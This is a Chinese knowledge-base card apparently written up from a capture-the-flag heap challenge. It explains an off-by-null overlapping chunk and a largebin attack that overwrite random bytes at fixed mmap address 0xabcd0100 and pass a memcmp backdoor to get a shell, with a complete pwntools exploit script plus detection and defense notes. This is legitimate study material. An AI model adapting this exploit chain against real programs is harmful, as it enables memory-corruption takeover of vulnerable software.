---
id: binary-pwn-heap-offby-null-largebin-attack-mmap-random-memcmp-backdoor
title: 无泄露堆题（glibc 2.23、禁 fastbin）：off-by-null 清 size 低字节两次缩块 overlapping，largebin attack 伪造 bk/bk_nextsize 让 malloc 返回固定 mmap 区 0xabcd00f0，覆写 0xabcd0100 的 0x30 随机字节过 memcmp backdoor
type: scenario
domain: binary
path: binary/pwn/heap
technique: offby-null-shrink-overlap-largebin-attack-mmap-random-backdoor
tags:
- pwn
- heap
- glibc-2.23
- off-by-null
- overlapping
- largebin-attack
- bk-nextsize
- mmap
- memcmp
- backdoor
- no-leak
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1333
  verified_at: '2026-12-16T22:04:34+08:00'
  notes: 已按修正后的卡片重新核对原文与 15 张截图：程序面 alloc/edit/delete/backdoor、init_proc mallopt(1,0)+mmap(0xABCD0000)+urandom 0x30 字节、off-by-null 0x511→0x500（截图 02/04/05）、两次 overlapping、largebin main_arena+1160（截图 09）、chunk2 bk=0xabcd00e0（截图 11）、chunk5 bk=0xabcd00e8/bk_nextsize=0xabcd00c3（截图 12）、返回 0xabcd00f0 后覆写 0xabcd0100（截图 14）、PoC 与交互均一致。已修正『触发 largebin attack』段写入地址：fwd->bk_nextsize->fd_nextsize 因 fd_nextsize 偏移 0x20 实际写入 0xabcd00c3+0x20=0xabcd00e3（截图 13 的 x/10gx 0xabcd00c3+8*4 显示该处为 chunk2 地址）；fwd->bk = victim 写 chunk5 堆内 bk 字段；bck=fwd->bk=0xabcd00e8 是指针值不是写入点，bck->fd=victim 写入 0xabcd00f8（截图 14 显示该处为 chunk2 地址）。无比赛名/题目名/来源 URL/文章 ID/作者（PoC 用 ./pwn），domain 与 path 首段一致（binary/pwn/heap），affected_versions 未设正确，dedup 判 new 成立。
url: /docs/binary/pwn/heap/binary-pwn-heap-offby-null-largebin-attack-mmap-random-memcmp-backdoor/
draft: false
kb_aliases:
- off-by-null 缩块两次 overlapping + largebin attack
- largebin attack 打固定 mmap 随机校验区
- 无 leak memcmp backdoor 堆题
- 0xabcd0100 覆写过校验
- bk bk_nextsize 伪造分配到 mmap
- mallopt 禁 fastbin off-by-null
---

## 一句话结论

一道无 show（无泄露）的 glibc 2.23 堆题：`edit` 在 `read` 后写 `*(note[idx]+n)=0` 形成 off-by-null，`mallopt(1,0)` 禁用了 fastbin，`init_proc` 用 `mmap(0xABCD0000,...)` 映射后把 `/dev/urandom` 的 0x30 字节写到 `0xABCD0100`，`backdoor` 读 0x30 字节与之 `memcmp` 相等即 `system("/bin/sh")`。利用先把大块 `prev_size` 伪造成 0x500、再两次 off-by-null 把 0x510 大小块的低字节清 0（0x511→0x500）并填/合并出 overlapping，取回 unsorted 中的 chunk2、chunk5；随后 largebin attack：伪造 largebin 块 chunk5 的 `bk=fake_chunk+8`、`bk_nextsize=fake_chunk-0x18-5` 与 unsorted 块 chunk2 的 `bk=fake_chunk`（`fake_chunk=0xabcd0100-0x20`），使 `malloc(0x40)` 把 chunk2 插进 largebin 时写坏链表指针并最终返回 `0xabcd00f0`——对这块内存写 0x40 字节全 0 即可覆盖 `0xabcd0100` 处的 0x30 随机字节，再向 backdoor 提交 0x30 个 0 通过 `memcmp` 拿 shell。

## 原理

- **程序面**：四个功能 alloc（`size` 1..0xFFFFF，`calloc(size,1)`，指针存 `note[idx]`、大小存相邻的 `note_size[idx]`）、edit（`read(0, note[idx], note_size[idx]); *(note[idx]+v2)=0;`，即 **off-by-null**）、delete（`free(note[idx]); note[idx]=0; note_size[idx]=0;`，无 UAF）、backdoor（读 0x30 字节与 `0xABCD0100` 比较，相等 `system("/bin/sh")`）。
- **初始化与不变量**：`init_proc` 先 `mallopt(1,0)` 禁止 fastbin；`mmap(0xABCD0000, 0x1000, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0)` 并要求返回 0xABCD0000；从 `/dev/urandom` 读 0x30 字节存入 `0xABCD0100`。全程没有输出函数 → 无法 leak 随机字节，只能走「任意写覆盖 `0xABCD0100`」。
- **为什么 off-by-null 能缩块**：edit 恰好写满 `note_size[idx]` 后再补一个 `\0` 到 `note[idx]+n`，当该字节落在下一个 chunk 的 size 最低字节上，就把大小从 `0x511`（chunk 0x510）清成 `0x500`；本块的 `prev_size` 可由前一块写满时覆盖（`edit(1,'a'*0x4f0+p64(0x500))` 把下一块（物理后继）的 `prev_size` 写成 0x500）。
- **overlapping（第一轮）**：布局三块一组（0x18 溢出源 + 0x508 目标大块 + 0x18）两组，最后一个 0x18 块防 top 合并：`edit(1,...p64(0x500)); edit(4,...p64(0x500)); dele(1); edit(0,'a'*0x18)` 触发 off-by-null 把 chunk1 的 size 清为 0x500；`add(0x18); add(0x4d8)` 正好把 0x500 的可用空间（0x4f0 = 0x500-2*SIZE_SZ）填满（0x4d8+0x18=0x4f0）；再 `dele(1); dele(2)` 令残留 `prev_size=0x500` 指回已空闲起点触发合并，吞掉相邻的 0x4d8 块；`add(0x30)` 后 `edit(7,'ffff')` 验证 `note[7]`（note+56）指向的块已被重叠、可被改写，随后 `add(0x4e0)`。
- **overlapping（第二轮）**：对 chunk4/chunk5/chunk3/chunk6 重复同一套（`dele(4); edit(3,'a'*0x18); add(0x18); add(0x4d8); dele(4); dele(5); add(0x40); edit(8,'ffff')`）。两次分配大小不同（0x30 与 0x40）的原因：前一个 largebin 只需伪造 `bk`，后一个还要伪造 `bk_nextsize`，且 largebin 里只有大小不同的块才需要 `bk_nextsize` 链。
- **largebin 安排**：`dele(2); add(0x4e8)`（0x4e8 大于 unsorted 中 chunk2 的 0x4f0 可用大小检查？原文效果是把它放回原位并把 chunk5 放入 largebin）；`dele(2)` 使 chunk2 再回 unsorted。此时 largebin 只有 chunk5，其 `fd_nextsize`/`bk_nextsize` 暂指向自己（位于 `main_arena+1160`）。
- **伪造与写入**：`fake_chunk = 0xabcd0100 - 0x20 = 0xabcd00e0`。经重叠的 `edit(7, ...)` 改 chunk2：`size=0x4f1`、`bk=fake_chunk`（0xabcd00e0）；`edit(8, ...)` 改 chunk5：`size=0x4e1`、`bk=fake_chunk+8`（0xabcd00e8）、`bk_nextsize=fake_chunk-0x18-5`（0xabcd00c3）。
- **触发 largebin attack**：`add(0x40)` 遍历 unsorted 时先沿 chunk2 的 `bk=0xabcd00e0` 走，发现该处 size 不合 → 将 chunk2 脱链插入 largebin，执行 `fwd->bk_nextsize->fd_nextsize = victim; fwd->bk = victim;`：`fd_nextsize` 偏移 0x20，`fwd->bk_nextsize->fd_nextsize` 实际写入 `0xabcd00c3+0x20=0xabcd00e3`（值是 chunk2 地址，原文正文即写 `*0xabcd00e3`）；`fwd->bk = victim` 写的是 chunk5 堆内 bk 字段；随后 `bck = fwd->bk = 0xabcd00e8`（0xabcd00e8 是指针值不是写入点），`bck->fd = victim` 再把 chunk2 地址写入 `0xabcd00e8+0x10=0xabcd00f8`，从而把 fake chunk 串起来（原文 gdb 验证写入与预想一致）；随后从伪造的 chunk 切出并最终把 malloc 返回到 `0xabcd00f0`（fake_chunk+0x10）。`bk_nextsize` 伪造成 `fake_chunk-0x18-5` 是为满足分配时对 size 的对齐/检查，原文实测 size 值 0x56 受 PIE 影响有偏差，失败可多试几次。
- **过 backdoor**：`edit(2, p64(0)*8)`（0x40 字节全 0）从 `0xabcd00f0` 起覆盖到 `0xabcd0130`，正好把 `0xabcd0100` 的 0x30 随机字节清零；选择 666 进入 backdoor 并发送 `p64(0)*6`（0x30 字节 0），`memcmp` 相等 → `system("/bin/sh")`（原文交互 shell 图 `ls` 成功）。

## 触发条件

- glibc 2.23（原文环境 `libc-2.23.so`；有 `mallopt(1,0)` 禁 fastbin），PIE 开启也无妨（攻击不用地址泄露）。
- 存在"写 `size` 字节后补 `\0`"的 off-by-null（或等价单字节 0 写）；能分配/释放到 free 后指针清空的菜单堆（无 UAF）。
- 程序把某个「校验目标」放在固定地址的 mmap 区域（本例 `0xABCD0000` 区、`0xABCD0100` 处 0x30 随机字节）且 `backdoor` 直接 `memcmp` 该地址；该地址已知（源码/反汇编常量）。
- largebin 链可存放至少两个不同大小的大块（用于 `bk_nextsize` 伪造）且能控制重叠块的编辑内容。

## 利用步骤

1. 读 init_proc/backdoor 确认 `mmap(0xABCD0000)` 返回固定地址、随机字节在 `0xABCD0100`、backdoor 触发方式（choice 666）与比较长度 0x30。
2. 初始 7 次分配：`add(0x18); add(0x508); add(0x18); add(0x18); add(0x508); add(0x18); add(0x18)`。
3. `edit(1,'a'*0x4f0+p64(0x500)); edit(4,'a'*0x4f0+p64(0x500))` 预写后继 `prev_size=0x500`；`dele(1); edit(0,'a'*0x18)` 触发 off-by-null 把大块 size 0x511→0x500。
4. `add(0x18); add(0x4d8); dele(1); dele(2); add(0x30); edit(7,'ffff'); add(0x4e0)` 完成第一轮 overlapping 并验证 chunk7 可编辑。
5. 第二轮：`dele(4); edit(3,'a'*0x18); add(0x18); add(0x4d8); dele(4); dele(5); add(0x40); edit(8,'ffff')`。
6. `dele(2); add(0x4e8); dele(2)` 把 chunk5 放入 largebin、chunk2 回 unsorted。
7. `edit(7, p64(0)*2+p64(0)+p64(0x4f1)+p64(0)+p64(0xabcd00e0))`；`edit(8, p64(0)*4+p64(0)+p64(0x4e1)+p64(0)+p64(0xabcd00e8)+p64(0)+p64(0xabcd00c3))`。
8. `add(0x40)` 触发 largebin attack 并把块返回在 `0xabcd00f0`；`edit(2, p64(0)*8)` 覆盖 `0xabcd0100` 起 0x30 字节。
9. `choice 666` 后发送 `p64(0)*6` 过 memcmp → shell。

## PoC

```python
from pwn import *
p = process('./pwn')

def add(size):
    p.recvuntil('Choice'); p.sendline('1'); p.recvuntil('?'); p.sendline(str(size))
def edit(idx, mes):
    p.recvuntil('Choice'); p.sendline('2'); p.recvuntil('?'); p.sendline(str(idx)); p.recvuntil('Content'); p.send(mes)
def dele(idx):
    p.recvuntil('Choice'); p.sendline('3'); p.recvuntil('?'); p.sendline(str(idx))

add(0x18); add(0x508); add(0x18)
add(0x18); add(0x508); add(0x18); add(0x18)

edit(1, 'a'*0x4f0 + p64(0x500))
edit(4, 'a'*0x4f0 + p64(0x500))
dele(1); edit(0, 'a'*0x18)

add(0x18); add(0x4d8)
dele(1); dele(2)
add(0x30); edit(7, 'ffff'); add(0x4e0)

dele(4); edit(3, 'a'*0x18)
add(0x18); add(0x4d8)
dele(4); dele(5)
add(0x40); edit(8, 'ffff')

dele(2); add(0x4e8)      # put chunk5 to largebin
dele(2)

content_addr = 0xabcd0100
fake_chunk = content_addr - 0x20

payload = p64(0)*2 + p64(0) + p64(0x4f1) + p64(0) + p64(fake_chunk)
edit(7, payload)
payload2 = p64(0)*4 + p64(0) + p64(0x4e1)
payload2 += p64(0) + p64(fake_chunk + 8)
payload2 += p64(0) + p64(fake_chunk - 0x18 - 5)
edit(8, payload2)

add(0x40)                # malloc lands at 0xabcd00f0
edit(2, p64(0)*8)        # zero the 0x30 random bytes at 0xabcd0100
p.sendlineafter('Choice: ', '666')
p.send(p64(0)*6)
p.interactive()
```

```text
largebin 插入时触发（原文）：fwd->bk_nextsize->fd_nextsize = victim;  fwd->bk = victim;
等价：chunk5->bk_nextsize->fd_nextsize = chunk2;  chunk5->bk = chunk2
伪造值：chunk2.bk = 0xabcd00e0；chunk5.bk = 0xabcd00e8；chunk5.bk_nextsize = 0xabcd00c3
```

## 变体与关联

- **off-by-null 缩块族**：[[binary-pwn-heap-offby-null-shrink-split-merge-stale-prev-size]]（不可控 prev_size 的 shrink-split-merge，残留 prev_size 合并出 0x710 大块）、[[binary-pwn-heap-glibc228-offby-null-prev-size-unlink-overlap]]、[[binary-pwn-heap-offby-null-high-glibc-bin-ptr-fake-chunk-unlink-overlap]]；本条是「可预先写 next 的 prev_size=0x500 + 清 size 低字节 + 重分配填满 + 再 free 合并」的两次 overlapping 变体。
- **largebin attack 族**：[[binary-pwn-heap-largebin-attack-fd-nextsize-null-skip-unlink-check-arbitrary-write]]、[[binary-pwn-heap-largebin-attack-version-diff-smaller-insert-bypass]]、[[binary-pwn-heap-largebin-attack-global-read-length-stack-overflow-orw]]、[[binary-pwn-heap-glibc238-offby-null-largebin-tcache-perthread-stdout-stack-rop]]；本条借 `bk` + `bk_nextsize` 双伪造把 chunk 直接分配到固定 mmap 地址（`0xabcd00f0`），目标不是 hook 而是覆盖随机校验区。
- **同类「随机校验/固定 mmap 区」设计**：程序用 `mmap` 固定地址（无 MAP_FIXED 但低地址 hint 命中）+ `/dev/urandom` 存校验值并与输入 `memcmp`；无泄露只能靠任意写/任意分配到该地址覆盖；若目标有 PIE 只要 mmap 地址为常量即可。
- **边界**：glibc ≥ 2.29 的 `chunksize(p)!=prevsize` 检查与 tcache（2.26+）会改变流程；`fake_chunk` 处 size 对齐值受 PIE 影响，原文说 alloc 失败可多试几次；若目标有输出/泄露可先读 0xABCD0100 直接过 backdoor。

## 检测与防御

- **检测**：非 show 菜单堆中出现 `read` 后补 `\0` 的写入点与 `0x508`/`0x18` 交替布局的分配序列；`mallopt(1,0)`、`mmap` 固定地址、`/dev/urandom` + `memcmp` 组合的后门；largebin 头 `bk`/`bk_nextsize` 被写成非堆/非 arena 地址。
- **防御**：编译期 `-D_FORTIFY_SOURCE` + 正确的 `read(fd, buf, size-1)` 避免 off-by-null；随机校验值保存在不可预测的堆/栈并加入签名/时间戳，不依赖“只有攻击者才知道的地址”；开启 ASLR 全随机化（`mmap` 用 `MAP_FIXED_NOREPLACE` 或随机地址）；升级 glibc（2.29+ 一致性检查、tcache 保护）。
